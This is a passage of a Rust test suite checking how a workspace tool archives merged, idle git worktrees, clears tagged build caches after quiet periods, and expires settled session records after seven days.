    impl Tidying {
        pub(super) fn new() -> Self {
            let setup = Setup::new();
            let remote = setup.project(&[
                ("README.md", "hello\n"),
                (
                    ".gitignore",
                    "target/\nplain/\nnode_modules/\n.venv/\n.env\n.DS_Store\n",
                ),
            ]);
            Tidying {
                setup,
                remote,
                clock: Arc::new(FakeClock::new()),
                sessions: Arc::default(),
            }
        }

        pub(super) async fn pushed(&self, name: &str) -> (WorkspaceId, PathBuf, String) {
            let id = self.setup.create(&self.remote, "main", name).await;
            let worktree = self.setup.workspaces.worktree(id).await.unwrap();
            git(&worktree, &["commit", "-q", "--allow-empty", "-m", "done"]);
            git(&worktree, &["push", "-q", "origin", "HEAD"]);
            let head = git(&worktree, &["rev-parse", "HEAD"]).trim().to_owned();
            (id, worktree, head)
        }

        pub(super) fn tidy(&self, state: &str, head: &str) -> Tidy {
            self.tidy_on(self.asking(state, head))
        }

        fn asking(&self, state: &str, head: &str) -> Workspaces {
            let (workspaces, _) = with_gh(
                &self.setup,
                &format!(
                    r#"[{{"number":7,"title":"Ship it","url":"https://github.com/o/r/pull/7","state":"{state}","isDraft":false,"reviewDecision":"APPROVED","statusCheckRollup":[],"headRefOid":"{head}"}}]"#
                ),
            );
            workspaces
        }

        fn tidy_on(&self, workspaces: Workspaces) -> Tidy {
            Tidy::new(
                Arc::new(workspaces),
                self.sessions.clone(),
                self.clock.clone(),
                ArchiveRefusals::default(),
            )
        }

        fn session(&self, id: WorkspaceId, terminal: TerminalId, state: SessionState) {
            self.write_session(SessionId::random(), id, terminal, state);
        }

        fn write_session(
            &self,
            session: SessionId,
            id: WorkspaceId,
            terminal: TerminalId,
            state: SessionState,
        ) {
            self.write_session_with(session, id, terminal, state, None);
        }

        fn write_session_with(
            &self,
            session: SessionId,
            id: WorkspaceId,
            terminal: TerminalId,
            state: SessionState,
            conversation: Option<&str>,
        ) {
            let mut store = self.setup.store.lock().unwrap();
            let record = AnyRecord::Session(Record {
                owner: self.setup.me,
                version: store.own_next_version().unwrap(),
                deleted: false,
                body: Session {
                    provider: foundry_proto::factory::Provider::Claude,
                    id: session,
                    workspace: id,
                    terminal,
                    model: "claude-opus-5-5".into(),
                    ran_model: None,
                    state,
                    name: None,
                    since: None,
                    folder: None,
                    conversation: conversation.map(str::to_owned),
                    transcript: None,
                    resumed_from: None,
                    account: None,
                    run: None,
                    origin: None,
                    director_thread: false,
                    cut_off: false,
                },
            });
            store.apply(&record, self.setup.me).unwrap();
        }

        fn live(&self, id: WorkspaceId) -> bool {
            !self.setup.record(id).unwrap().deleted
        }
    }

    pub(super) fn cache(worktree: &Path, name: &str, tag: Option<&str>) -> PathBuf {
        let dir = worktree.join(name);
        std::fs::create_dir_all(dir.join("debug")).unwrap();
        std::fs::write(dir.join("debug").join("big.bin"), "build output").unwrap();
        if let Some(tag) = tag {
            std::fs::write(dir.join("CACHEDIR.TAG"), tag).unwrap();
        }
        dir
    }

    #[tokio::test]
    async fn a_merged_workspace_quiet_for_an_hour_is_archived_keeping_its_branch() {
        let t = Tidying::new();
        let (id, worktree, head) = t.pushed("merged").await;
        let mut tidy = t.tidy("MERGED", &head);

        tidy.pass().await;
        t.clock.advance(MERGED_QUIET_FOR - Duration::from_secs(1));
        tidy.pass().await;
        assert!(t.live(id), "archived before it was quiet for an hour");
        assert!(worktree.exists());

        t.clock.advance(Duration::from_secs(1));
        tidy.pass().await;
        assert!(!t.live(id), "a merged, quiet workspace was kept");
        assert!(!worktree.exists());
        let clone = t.setup.clone_of(t.remote.project);
        git(&clone, &["rev-parse", "--verify", "refs/heads/merged"]);
    }

    mod settled_sessions {
        use super::*;

        fn session_of(t: &Tidying, session: SessionId) -> Record<Session> {
            t.setup
                .store
                .lock()
                .unwrap()
                .session(session)
                .unwrap()
                .unwrap()
        }

        fn assert_kept(t: &Tidying, session: SessionId) {
            let record = session_of(t, session);
            assert!(!record.deleted, "the session record was deleted");
            assert!(record.body.state.is_ended());
            assert_eq!(record.body.conversation.as_deref(), Some("conv-a"));
        }

        #[tokio::test]
        async fn an_archive_by_hand_keeps_an_ended_session_record_with_its_conversation() {
            let t = Tidying::new();
            let (id, worktree, _) = t.pushed("by-hand").await;
            let terminal = t.setup.sleeper(id, &worktree).await;
            let session = SessionId::random();
            t.write_session_with(
                session,
                id,
                terminal,
                SessionState::Finished,
                Some("conv-a"),
            );

            t.setup.workspaces.archive(id, false).await.unwrap();

            assert!(!t.live(id));
            assert_kept(&t, session);
        }

        #[tokio::test]
        async fn the_tidys_hour_archive_keeps_an_ended_session_record_with_its_conversation() {
            let t = Tidying::new();
            let (id, _, head) = t.pushed("merged-settled").await;
            let session = SessionId::random();
            t.write_session_with(
                session,
                id,
                TerminalId::random(),
                SessionState::Finished,
                Some("conv-a"),
            );
            let mut tidy = t.tidy("MERGED", &head);

            tidy.pass().await;
            t.clock.advance(MERGED_QUIET_FOR);
            tidy.pass().await;

            assert!(!t.live(id), "the merged, quiet workspace was kept");
            assert_kept(&t, session);
        }
    }

    #[tokio::test]
    async fn an_idle_session_leaves_a_workspace_quiet_and_is_closed_by_its_archive() {
        let t = Tidying::new();
        let (id, worktree, head) = t.pushed("idle").await;
        let terminal = t.setup.sleeper(id, &worktree).await;
        t.session(id, terminal, SessionState::Idle);
        let mut tidy = t.tidy("MERGED", &head);

        tidy.pass().await;
        t.clock.advance(MERGED_QUIET_FOR);
        tidy.pass().await;

        assert!(!t.live(id));
        assert!(t.setup.terminals_of(id).iter().all(|r| r.deleted));
    }

    #[tokio::test]
    async fn a_quiet_archive_closes_its_terminals_through_the_closer_it_was_given() {
        let t = Tidying::new();
        let (id, worktree, head) = t.pushed("idle").await;
        let terminal = t.setup.sleeper(id, &worktree).await;
        t.session(id, terminal, SessionState::Idle);
        let closed: Arc<Mutex<Vec<TerminalId>>> = Arc::default();
        let workspaces = t.asking("MERGED", &head);
        workspaces.close_terminals_with({
            let closed = closed.clone();
            let terminals = t.setup.terminals.clone();
            Box::new(move |terminal| {
                closed.lock().unwrap().push(terminal);
                let terminals = terminals.clone();
                Box::pin(async move { terminals.close(terminal).await })
            })
        });
        let mut tidy = t.tidy_on(workspaces);

        tidy.pass().await;
        t.clock.advance(MERGED_QUIET_FOR);
        tidy.pass().await;

        assert!(!t.live(id), "the merged, quiet workspace was kept");
        assert_eq!(*closed.lock().unwrap(), [terminal]);
    }

    #[tokio::test]
    async fn a_busy_session_or_a_shell_keeps_a_merged_workspace_and_restarts_its_quiet() {
        for state in [
            SessionState::Starting,
            SessionState::Working,
            SessionState::WaitingForYou,
            SessionState::Stuck,
            SessionState::Unreachable,
        ] {
            let t = Tidying::new();
            let (id, worktree, head) = t.pushed("busy").await;
            let terminal = t.setup.sleeper(id, &worktree).await;
            t.session(id, terminal, state);
            let mut tidy = t.tidy("MERGED", &head);

            tidy.pass().await;
            t.clock.advance(MERGED_QUIET_FOR * 3);
            tidy.pass().await;
            assert!(t.live(id), "{state:?} let the workspace be archived");

            t.session(id, terminal, SessionState::Idle);
            tidy.pass().await;
            assert!(t.live(id), "{state:?}: quiet was not counted again");
            t.clock.advance(MERGED_QUIET_FOR);
            tidy.pass().await;
            assert!(!t.live(id), "{state:?}: an idle session kept it");
        }

        let t = Tidying::new();
        let (id, worktree, head) = t.pushed("shell").await;
        t.setup.sleeper(id, &worktree).await;
        let mut tidy = t.tidy("MERGED", &head);
        tidy.pass().await;
        t.clock.advance(MERGED_QUIET_FOR * 3);
        tidy.pass().await;
        assert!(t.live(id), "a running shell let the workspace be archived");
    }

    #[tokio::test]
    async fn an_open_or_closed_pull_request_keeps_its_workspace() {
        for state in ["OPEN", "CLOSED"] {
            let t = Tidying::new();
            let (id, worktree, head) = t.pushed("open").await;
            let mut tidy = t.tidy(state, &head);
            tidy.pass().await;
            t.clock.advance(MERGED_QUIET_FOR * 3);
            tidy.pass().await;
            assert!(t.live(id), "{state} was archived");
            assert!(worktree.exists());
        }
    }

    #[tokio::test]
    async fn a_merged_workspace_holding_work_is_kept_with_that_work() {
        let t = Tidying::new();
        let (loose, loose_tree, head) = t.pushed("loose").await;
        std::fs::write(loose_tree.join("notes.txt"), "mine").unwrap();
        let mut tidy = t.tidy("MERGED", &head);
        tidy.pass().await;
        t.clock.advance(MERGED_QUIET_FOR);
        tidy.pass().await;
        assert!(t.live(loose));
        assert_eq!(
            std::fs::read_to_string(loose_tree.join("notes.txt")).unwrap(),
            "mine"
        );

        let t = Tidying::new();
        let (ahead, ahead_tree, head) = t.pushed("ahead").await;
        git(
            &ahead_tree,
            &["commit", "-q", "--allow-empty", "-m", "after"],
        );
        let mut tidy = t.tidy("MERGED", &head);
        tidy.pass().await;
        t.clock.advance(MERGED_QUIET_FOR);
        tidy.pass().await;
        assert!(t.live(ahead));
    }

    #[tokio::test]
    async fn a_factory_workspace_is_left_to_the_factory() {
        let t = Tidying::new();
        let id = t
            .setup
            .make(
                &t.remote,
                "fac",
                new_branch("main", "fac/1-1"),
                Provision::None,
                tag(t.remote.project, "owner__repo__1__1"),
            )
            .await
            .unwrap();
        let worktree = t.setup.workspaces.worktree(id).await.unwrap();
        git(&worktree, &["commit", "-q", "--allow-empty", "-m", "done"]);
        git(&worktree, &["push", "-q", "origin", "HEAD"]);
        let head = git(&worktree, &["rev-parse", "HEAD"]).trim().to_owned();
        let target = cache(&worktree, "target", Some(CACHE_TAG));
        let mut tidy = t.tidy("MERGED", &head);

        tidy.pass().await;
        t.clock.advance(BUILD_QUIET_FOR * 2);
        tidy.pass().await;

        assert!(t.live(id));
        assert!(target.exists());
    }

    #[tokio::test]
    async fn a_workspace_quiet_for_twelve_hours_loses_only_its_ignored_tagged_caches() {
        let t = Tidying::new();
        let (id, worktree, head) = t.pushed("cached").await;
        let target = cache(&worktree, "target", Some(CACHE_TAG));
        let plain = cache(&worktree, "plain", None);
        let wrong = cache(&worktree, "plain2", Some("not a cache\n"));
        std::fs::write(worktree.join(".gitignore"), "target/\nplain/\nplain2/\n").unwrap();
        git(&worktree, &["commit", "-qam", "ignore plain2"]);
        git(&worktree, &["push", "-q", "origin", "HEAD"]);
        let tracked = cache(&worktree, "tracked", Some(CACHE_TAG));
        git(&worktree, &["add", "tracked"]);
        git(&worktree, &["commit", "-q", "-m", "tracked cache"]);
        git(&worktree, &["push", "-q", "origin", "HEAD"]);
        let mut tidy = t.tidy("OPEN", &head);

        tidy.pass().await;
        t.clock.advance(BUILD_QUIET_FOR - Duration::from_secs(1));
        tidy.pass().await;
        assert!(target.exists(), "a cache went before 12 quiet hours");

        t.clock.advance(Duration::from_secs(1));
        tidy.pass().await;
        assert!(!target.exists(), "an ignored, tagged cache was kept");
        assert!(plain.join("debug").join("big.bin").exists());
        assert!(wrong.join("debug").join("big.bin").exists());
        assert!(tracked.join("debug").join("big.bin").exists());
        assert!(t.live(id));
        assert!(worktree.join("README.md").exists());
    }

    #[tokio::test]
    async fn a_busy_workspace_keeps_its_caches_and_a_cache_made_again_waits_for_a_new_quiet() {
        let t = Tidying::new();
        let (id, worktree, head) = t.pushed("rebuilt").await;
        let terminal = t.setup.sleeper(id, &worktree).await;
        t.session(id, terminal, SessionState::Working);
        let target = cache(&worktree, "target", Some(CACHE_TAG));
        let mut tidy = t.tidy("OPEN", &head);

        tidy.pass().await;
        t.clock.advance(BUILD_QUIET_FOR * 2);
        tidy.pass().await;
        assert!(target.exists(), "a busy workspace lost its cache");

        t.session(id, terminal, SessionState::Idle);
        tidy.pass().await;
        t.clock.advance(BUILD_QUIET_FOR);
        tidy.pass().await;
        assert!(!target.exists());

        cache(&worktree, "target", Some(CACHE_TAG));
        t.clock.advance(BUILD_QUIET_FOR);
        tidy.pass().await;
        assert!(
            target.exists(),
            "a cache was cleared twice in one quiet stretch"
        );
    }

    #[tokio::test]
    async fn a_turn_or_a_shell_between_two_passes_restarts_the_quiet_count() {
        let t = Tidying::new();
        let (id, worktree, head) = t.pushed("turn").await;
        let terminal = t.setup.sleeper(id, &worktree).await;
        let session = SessionId::random();
        t.write_session(session, id, terminal, SessionState::Idle);
        let target = cache(&worktree, "target", Some(CACHE_TAG));
        let mut tidy = t.tidy("MERGED", &head);

        tidy.pass().await;
        t.write_session(session, id, terminal, SessionState::Working);
        t.write_session(session, id, terminal, SessionState::Idle);
        t.clock.advance(BUILD_QUIET_FOR);
        tidy.pass().await;
        assert!(t.live(id), "archived minutes after a turn");
        assert!(target.exists(), "a cache went minutes after a turn");

        let shell = t.setup.sleeper(id, &worktree).await;
        t.setup.terminals.close(shell).await.unwrap();
        t.clock.advance(BUILD_QUIET_FOR);
        tidy.pass().await;
        assert!(t.live(id), "archived minutes after a shell");
        assert!(target.exists(), "a cache went minutes after a shell");

        t.clock.advance(MERGED_QUIET_FOR);
        tidy.pass().await;
        assert!(!t.live(id), "an hour with nothing new kept it");
    }

    #[tokio::test]
    async fn a_workspace_used_after_the_pass_found_it_quiet_is_not_archived() {
        let t = Tidying::new();
        let (id, worktree, head) = t.pushed("used").await;
        let found = |last_change| QuietArchive::Merged {
            last_change,
            head: head.clone(),
        };
        let terminal = t.setup.sleeper(id, &worktree).await;
        let session = SessionId::random();
        t.write_session(session, id, terminal, SessionState::Idle);
        let inner = &t.setup.workspaces.inner;
        let quiet = inner.last_change(id).await.unwrap();

        t.write_session(session, id, terminal, SessionState::Working);
        let refused = t
            .setup
            .workspaces
            .archive_quiet(id, found(quiet), Vec::new)
            .await
            .unwrap_err();
        assert!(matches!(refused, WorkspaceError::Used(w) if w == id));
        assert!(t.live(id));
        assert!(worktree.exists());
        assert!(
            t.setup.terminals_of(id).iter().all(|r| !r.deleted),
            "a working session's terminal was closed"
        );

        let quiet = inner.last_change(id).await.unwrap();
        t.setup
            .workspaces
            .archive_quiet(id, found(quiet), Vec::new)
            .await
            .unwrap();
        assert!(!t.live(id));
    }

    #[tokio::test]
    async fn a_workspace_used_after_the_pass_found_it_quiet_keeps_its_caches() {
        let t = Tidying::new();
        let (id, worktree, _) = t.pushed("building").await;
        let terminal = t.setup.sleeper(id, &worktree).await;
        t.session(id, terminal, SessionState::Idle);
        let target = cache(&worktree, "target", Some(CACHE_TAG));
        let inner = &t.setup.workspaces.inner;
        let quiet = inner.last_change(id).await.unwrap();

        t.setup.sleeper(id, &worktree).await;
        let refused = t
            .setup
            .workspaces
            .clear_caches(id, quiet)
            .await
            .unwrap_err();
        assert!(matches!(refused, WorkspaceError::Used(w) if w == id));
        assert!(target.join("debug").join("big.bin").exists());
    }

    #[tokio::test]
    async fn a_factory_session_without_its_workspaces_marker_is_not_quiet() {
        let t = Tidying::new();
        let (id, worktree, head) = t.pushed("unmarked").await;
        let terminal = t.setup.sleeper(id, &worktree).await;
        let session = SessionId::random();
        t.write_session(session, id, terminal, SessionState::Idle);
        t.sessions.factory.lock().unwrap().push(session);
        let target = cache(&worktree, "target", Some(CACHE_TAG));
        let mut tidy = t.tidy("MERGED", &head);

        tidy.pass().await;
        t.clock.advance(BUILD_QUIET_FOR);
        tidy.pass().await;
        assert!(t.live(id), "archived under a factory session");
        assert!(target.exists(), "a factory session lost its cache");

        let quiet = QuietArchive::Merged {
            last_change: t.setup.workspaces.inner.last_change(id).await.unwrap(),
            head: head.clone(),
        };
        let refused = t
            .setup
            .workspaces
            .archive_quiet(id, quiet, move || vec![session])
            .await
            .unwrap_err();
        assert!(
            matches!(refused, WorkspaceError::Dirty(dirty) if dirty.factory_sessions == [session])
        );

        t.sessions.factory.lock().unwrap().clear();
        tidy.pass().await;
        t.clock.advance(MERGED_QUIET_FOR);
        tidy.pass().await;
        assert!(!t.live(id));
    }

    #[tokio::test]
    async fn a_merged_workspace_holding_an_ignored_file_no_tool_makes_again_is_kept() {
        for kept in [".env", "plain/notes.txt", "web/.env"] {
            let t = Tidying::new();
            let (id, worktree, head) = t.pushed("secrets").await;
            let file = worktree.join(kept);
            std::fs::create_dir_all(file.parent().unwrap()).unwrap();
            std::fs::write(&file, "mine").unwrap();
            let mut tidy = t.tidy("MERGED", &head);
            tidy.pass().await;
            t.clock.advance(MERGED_QUIET_FOR);
            tidy.pass().await;
            assert!(t.live(id), "{kept} went with its workspace");
            assert_eq!(std::fs::read_to_string(&file).unwrap(), "mine");

            std::fs::remove_file(&file).unwrap();
            if file.parent() != Some(worktree.as_path()) {
                std::fs::remove_dir(file.parent().unwrap()).unwrap();
            }
            tidy.pass().await;
            assert!(!t.live(id), "{kept}: kept with nothing left to lose");
        }
    }

    #[tokio::test]
    async fn build_output_and_installed_packages_do_not_keep_a_merged_workspace() {
        let t = Tidying::new();
        let (id, worktree, _) = t.pushed("built").await;
        cache(&worktree, "target", Some(CACHE_TAG));
        cache(&worktree, "plain", Some(CACHE_TAG));
        cache(&worktree, "node_modules", None);
        cache(&worktree, "web/node_modules", None);
        std::fs::write(worktree.join("web").join("index.html"), "page").unwrap();
        git(&worktree, &["add", "web/index.html"]);
        git(&worktree, &["commit", "-q", "-m", "page"]);
        git(&worktree, &["push", "-q", "origin", "HEAD"]);
        let head = git(&worktree, &["rev-parse", "HEAD"]).trim().to_owned();
        std::fs::write(worktree.join(".DS_Store"), "finder").unwrap();
        let mut tidy = t.tidy("MERGED", &head);
        tidy.pass().await;
        t.clock.advance(MERGED_QUIET_FOR);
        tidy.pass().await;
        assert!(!t.live(id));
    }

    #[tokio::test]
    async fn a_tagged_virtualenv_is_not_a_build_cache() {
        let t = Tidying::new();
        let (_, worktree, head) = t.pushed("python").await;
        let venv = cache(&worktree, ".venv", Some(CACHE_TAG));
        std::fs::write(venv.join("pyvenv.cfg"), "home = /usr/bin\n").unwrap();
        let target = cache(&worktree, "target", Some(CACHE_TAG));
        let mut tidy = t.tidy("OPEN", &head);
        tidy.pass().await;
        t.clock.advance(BUILD_QUIET_FOR);
        tidy.pass().await;
        assert!(!target.exists());
        assert!(venv.join("debug").join("big.bin").exists());
    }

    #[tokio::test]
    async fn a_cache_that_could_not_be_moved_is_tried_again_at_the_next_pass() {
        let t = Tidying::new();
        let (_, worktree, head) = t.pushed("stubborn").await;
        let target = cache(&worktree, "target", Some(CACHE_TAG));
        let removing = t.setup.data.path().join("removing");
        std::fs::write(&removing, "in the way").unwrap();
        let mut tidy = t.tidy("OPEN", &head);
        tidy.pass().await;
        t.clock.advance(BUILD_QUIET_FOR);
        tidy.pass().await;
        assert!(target.join("CACHEDIR.TAG").exists());
        assert!(target.join("debug").join("big.bin").exists());

        std::fs::remove_file(&removing).unwrap();
        tidy.pass().await;
        assert!(!target.exists(), "a failed clear was not tried again");
    }

    #[tokio::test]
    async fn an_idle_session_not_known_to_be_at_rest_is_not_quiet() {
        let t = Tidying::new();
        let (id, worktree, head) = t.pushed("server").await;
        let terminal = t.setup.sleeper(id, &worktree).await;
        let session = SessionId::random();
        t.write_session(session, id, terminal, SessionState::Idle);
        t.sessions.at_work.lock().unwrap().push(session);
        let target = cache(&worktree, "target", Some(CACHE_TAG));
        let mut tidy = t.tidy("MERGED", &head);

        tidy.pass().await;
        t.clock.advance(BUILD_QUIET_FOR);
        tidy.pass().await;
        assert!(t.live(id), "archived under a running dev server");
        assert!(target.exists(), "a running job lost its cache");

        t.sessions.at_work.lock().unwrap().clear();
        tidy.pass().await;
        t.clock.advance(MERGED_QUIET_FOR);
        tidy.pass().await;
        assert!(!t.live(id));
    }

    #[tokio::test]
    async fn a_workspace_that_moved_on_from_its_merged_pull_request_is_kept() {
        for (name, on) in [("same", None), ("next", Some("next-2"))] {
            for commits in [0, 1] {
                if on.is_none() && commits == 0 {
                    continue;
                }
                let t = Tidying::new();
                let (id, worktree, head) = t.pushed(name).await;
                if let Some(branch) = on {
                    git(&worktree, &["checkout", "-q", "-b", branch]);
                }
                for _ in 0..commits {
                    git(&worktree, &["commit", "-q", "--allow-empty", "-m", "more"]);
                }
                git(&worktree, &["push", "-q", "origin", "HEAD"]);
                let mut tidy = t.tidy("MERGED", &head);
                tidy.pass().await;
                t.clock.advance(MERGED_QUIET_FOR);
                tidy.pass().await;
                assert!(t.live(id), "{on:?} with {commits} more was archived");
                assert!(worktree.exists());
            }
        }
    }

    #[tokio::test]
    async fn a_prompt_sent_while_github_is_asked_keeps_the_workspace_and_its_caches() {
        for (state, quiet_for) in [("MERGED", MERGED_QUIET_FOR), ("OPEN", BUILD_QUIET_FOR)] {
            let t = Tidying::new();
            let (id, worktree, head) = t.pushed("prompted").await;
            let terminal = t.setup.sleeper(id, &worktree).await;
            let session = SessionId::random();
            t.write_session(session, id, terminal, SessionState::Idle);
            let target = cache(&worktree, "target", Some(CACHE_TAG));
            let mut tidy = t.tidy(state, &head);
            let gh = t.setup.remotes.path().join("gh");
            let (asking, answer) = (gh.join("asking"), gh.join("answer"));
            let script = std::fs::read_to_string(gh.join("gh")).unwrap();
            let held = format!(
                "#!/bin/sh\ntouch '{}'\nwhile [ ! -e '{}' ]; do sleep 0.05; done\n",
                asking.display(),
                answer.display()
            );
            std::fs::write(gh.join("gh"), script.replacen("#!/bin/sh\n", &held, 1)).unwrap();

            tidy.pass().await;
            t.clock.advance(quiet_for);
            let prompted = async {
                let deadline = Instant::now() + WAIT;
                while !asking.exists() {
                    assert!(Instant::now() < deadline, "gh was never asked");
                    tokio::time::sleep(Duration::from_millis(20)).await;
                }
                t.write_session(session, id, terminal, SessionState::Working);
                std::fs::write(&answer, "").unwrap();
            };
            tokio::join!(tidy.pass(), prompted);

            assert!(t.live(id), "{state}: archived under a working session");
            assert!(t.setup.terminals_of(id).iter().all(|r| !r.deleted));
            assert!(
                target.join("debug").join("big.bin").exists(),
                "{state}: a working session lost its cache"
            );
        }
    }

    #[tokio::test]
    async fn a_shell_beside_an_idle_session_keeps_the_workspace_whichever_came_first() {
        for shell_first in [true, false] {
            let t = Tidying::new();
            let (id, worktree, head) = t.pushed("both").await;
            let first = t.setup.sleeper(id, &worktree).await;
            let second = t.setup.sleeper(id, &worktree).await;
            let (shell, agent) = if shell_first {
                (first, second)
            } else {
                (second, first)
            };
            t.session(id, agent, SessionState::Idle);
            let target = cache(&worktree, "target", Some(CACHE_TAG));
            let mut tidy = t.tidy("MERGED", &head);

            tidy.pass().await;
            t.clock.advance(BUILD_QUIET_FOR);
            tidy.pass().await;
            assert!(t.live(id), "shell first {shell_first}: archived");
            assert!(t.setup.terminals_of(id).iter().all(|r| !r.deleted));
            assert!(target.exists(), "shell first {shell_first}: cache gone");

            t.setup.terminals.close(shell).await.unwrap();
            tidy.pass().await;
            assert!(t.live(id), "shell first {shell_first}: no new quiet hour");
            t.clock.advance(MERGED_QUIET_FOR);
            tidy.pass().await;
            assert!(!t.live(id), "shell first {shell_first}: kept");
        }
    }
}

mod settled_expiry {
    use super::*;
    use crate::clock::FakeClock;
    use crate::sessions::expiry::SETTLED_FOR;
    use crate::sessions::{Config, Sessions};
    use crate::wall::WallClock;
    use crate::workspaces::tidy::{ArchiveRefusals, Tidy, UNSHIPPED_QUIET_FOR};
    use std::sync::atomic::{AtomicU64, Ordering};

    const T: u64 = 1_764_547_200_000;

    fn window() -> u64 {
        u64::try_from(SETTLED_FOR.as_millis()).unwrap()
    }

    fn past_the_window() -> u64 {
        T + window() + 24 * 60 * 60 * 1000
    }

    struct FakeWall(AtomicU64);

    impl FakeWall {
        fn set(&self, now: u64) {
            self.0.store(now, Ordering::SeqCst);
        }
    }

    impl WallClock for FakeWall {
        fn now(&self) -> u64 {
            self.0.load(Ordering::SeqCst)
        }
    }

    struct Expiring {
        setup: Setup,
        remote: Remote,
        wall: Arc<FakeWall>,
        clock: Arc<FakeClock>,
        sessions: Arc<Sessions>,
    }

    impl Expiring {
        fn new() -> Self {
            let setup = Setup::new();
            let remote = setup.project(&[("README.md", "hello\n")]);
            let wall = Arc::new(FakeWall(AtomicU64::new(T)));
            let sessions = Arc::new(
                Sessions::new(
                    setup.me,
                    setup.store.clone(),
                    setup.terminals.clone(),
                    setup.data.path(),
                    Config {
                        codex: vec!["codex".into()],
                        agy: vec!["agy".into()],
                        grok: vec!["grok".into()],
                        foundryd: "foundryd".into(),
                        claude: vec!["false".into()],
                        claude_json: setup.data.path().join(".claude.json"),
                        hook_port: 9,
                        gateway_url: None,
                        sandbox: None,
                    },
                )
                .with_wall(wall.clone()),
            );
            Expiring {
                setup,
                remote,
                wall,
                clock: Arc::new(FakeClock::new()),
                sessions,
            }
        }

        fn tidy(&self) -> Tidy {
            let (workspaces, _) = with_gh(&self.setup, "[]");
            Tidy::new(
                Arc::new(workspaces),
                self.sessions.clone(),
                self.clock.clone(),
                ArchiveRefusals::default(),
            )
        }

        async fn closed_terminal(&self, id: WorkspaceId, cwd: &Path) -> TerminalId {
            let terminal = self.setup.sleeper(id, cwd).await;
            self.setup.terminals.close(terminal).await.unwrap();
            terminal
        }

        async fn exited(&self, id: WorkspaceId, cwd: &Path) -> TerminalId {
            let argv = ["/bin/sh", "-c", "exit 0"].map(String::from);
            let terminal = self
                .setup
                .terminals
                .start(id, cwd, &argv, &[])
                .await
                .unwrap();
            let deadline = Instant::now() + WAIT;
            while !self
                .setup
                .terminals_of(id)
                .iter()
                .any(|r| r.body.id == terminal && r.body.state == TerminalState::Exited)
            {
                assert!(Instant::now() < deadline, "the terminal never exited");
                tokio::time::sleep(Duration::from_millis(20)).await;
            }
            terminal
        }

        fn settled(&self, id: WorkspaceId, terminal: TerminalId) -> Session {
            Session {
                provider: foundry_proto::factory::Provider::Claude,
                id: SessionId::random(),
                workspace: id,
                terminal,
                model: "claude-opus-5-5".into(),
                ran_model: None,
                state: SessionState::Finished,
                name: Some("a name".into()),
                since: Some(T),
                folder: Some("/work/folder".into()),
                conversation: Some("conversation-1".into()),
                transcript: Some("/work/transcript.jsonl".into()),
                resumed_from: Some(SessionId::random()),
                account: None,
                run: None,
                origin: None,
                director_thread: false,
                cut_off: false,
            }
        }

        fn write(&self, owner: MachineId, body: Session) -> SessionId {
            let session = body.id;
            let mut store = self.setup.store.lock().unwrap();
            let version = if owner == self.setup.me {
                store.own_next_version().unwrap()
            } else {
                1
            };
            let record = AnyRecord::Session(Record {
                owner,
                version,
                deleted: false,
                body,
            });
            store.apply(&record, owner).unwrap();
            session
        }

        fn record(&self, session: SessionId, owner: MachineId) -> Record<Session> {
            let store = self.setup.store.lock().unwrap();
            store
                .since(owner, 0)
                .unwrap()
                .into_iter()
                .filter_map(|record| match record {
                    AnyRecord::Session(r) if r.body.id == session => Some(r),
                    _ => None,
                })
                .next_back()
                .unwrap()
        }

        async fn workspace(&self) -> (WorkspaceId, PathBuf) {
            let id = self.setup.create(&self.remote, "main", "expiring").await;
            let worktree = self.setup.workspaces.worktree(id).await.unwrap();
            (id, worktree)
        }
    }

    #[tokio::test]
    async fn a_settled_session_is_kept_a_millisecond_short_of_seven_days_and_deleted_at_seven() {
        let t = Expiring::new();
        let (id, worktree) = t.workspace().await;
        let terminal = t.closed_terminal(id, &worktree).await;
        let body = t.settled(id, terminal);
        let before = body.clone();
        let session = t.write(t.setup.me, body);
        let mut tidy = t.tidy();
        assert_eq!(window(), 7 * 24 * 60 * 60 * 1000);

        t.wall.set(T + window() - 1);
        tidy.pass().await;
        assert!(!t.record(session, t.setup.me).deleted, "deleted early");

        t.wall.set(T + window());
        tidy.pass().await;
        let after = t.record(session, t.setup.me);
        assert!(after.deleted, "kept at seven days");
        assert_eq!(
            after.body,
            Session {
                folder: None,
                conversation: None,
                transcript: None,
                resumed_from: None,
                ..before
            }
        );
    }

    #[tokio::test]
    async fn an_ended_session_whose_terminal_is_still_there_is_not_deleted_and_its_terminal_stays()
    {
        let t = Expiring::new();
        let (id, worktree) = t.workspace().await;
        let terminal = t.setup.sleeper(id, &worktree).await;
        let session = t.write(t.setup.me, t.settled(id, terminal));
        let mut tidy = t.tidy();

        t.wall.set(past_the_window());
        tidy.pass().await;

        assert!(!t.record(session, t.setup.me).deleted);
        let records = t.setup.terminals_of(id);
        let record = records.iter().rfind(|r| r.body.id == terminal).unwrap();
        assert!(!record.deleted);
        assert_eq!(record.body.state, TerminalState::Running);
    }

    #[tokio::test]
    async fn a_session_on_an_exited_terminal_that_is_not_closed_is_not_deleted_and_its_terminal_stays()
     {
        let t = Expiring::new();
        let (id, worktree) = t.workspace().await;
        let terminal = t.exited(id, &worktree).await;
        let session = t.write(t.setup.me, t.settled(id, terminal));
        let mut tidy = t.tidy();

        t.wall.set(past_the_window());
        tidy.pass().await;

        let after = t.record(session, t.setup.me);
        assert!(!after.deleted);
        assert_eq!(after.body.conversation.as_deref(), Some("conversation-1"));
        let records = t.setup.terminals_of(id);
        let record = records.iter().rfind(|r| r.body.id == terminal).unwrap();
        assert!(!record.deleted);
        assert_eq!(record.body.state, TerminalState::Exited);
    }

    #[tokio::test]
    async fn another_machines_settled_session_is_never_touched() {
        let t = Expiring::new();
        let (id, worktree) = t.workspace().await;
        let terminal = t.closed_terminal(id, &worktree).await;
        let peer = MachineId::random();
        let session = t.write(peer, t.settled(id, terminal));
        let before = t.record(session, peer);
        let mut tidy = t.tidy();

        t.wall.set(past_the_window());
        tidy.pass().await;

        assert_eq!(t.record(session, peer), before);
        assert!(!before.deleted);
    }

    #[tokio::test]
    async fn a_session_with_no_conversation_or_one_that_is_not_ended_is_not_deleted() {
        let t = Expiring::new();
        let (id, worktree) = t.workspace().await;
        let terminal = t.closed_terminal(id, &worktree).await;
        let mut bare = t.settled(id, terminal);
        bare.conversation = None;
        let mut idle = t.settled(id, terminal);
        idle.state = SessionState::Idle;
        let bare = t.write(t.setup.me, bare);
        let idle = t.write(t.setup.me, idle);
        let mut tidy = t.tidy();

        t.wall.set(past_the_window());
        tidy.pass().await;

        assert!(!t.record(bare, t.setup.me).deleted, "no conversation");
        assert!(!t.record(idle, t.setup.me).deleted, "not ended");
    }

    #[tokio::test]
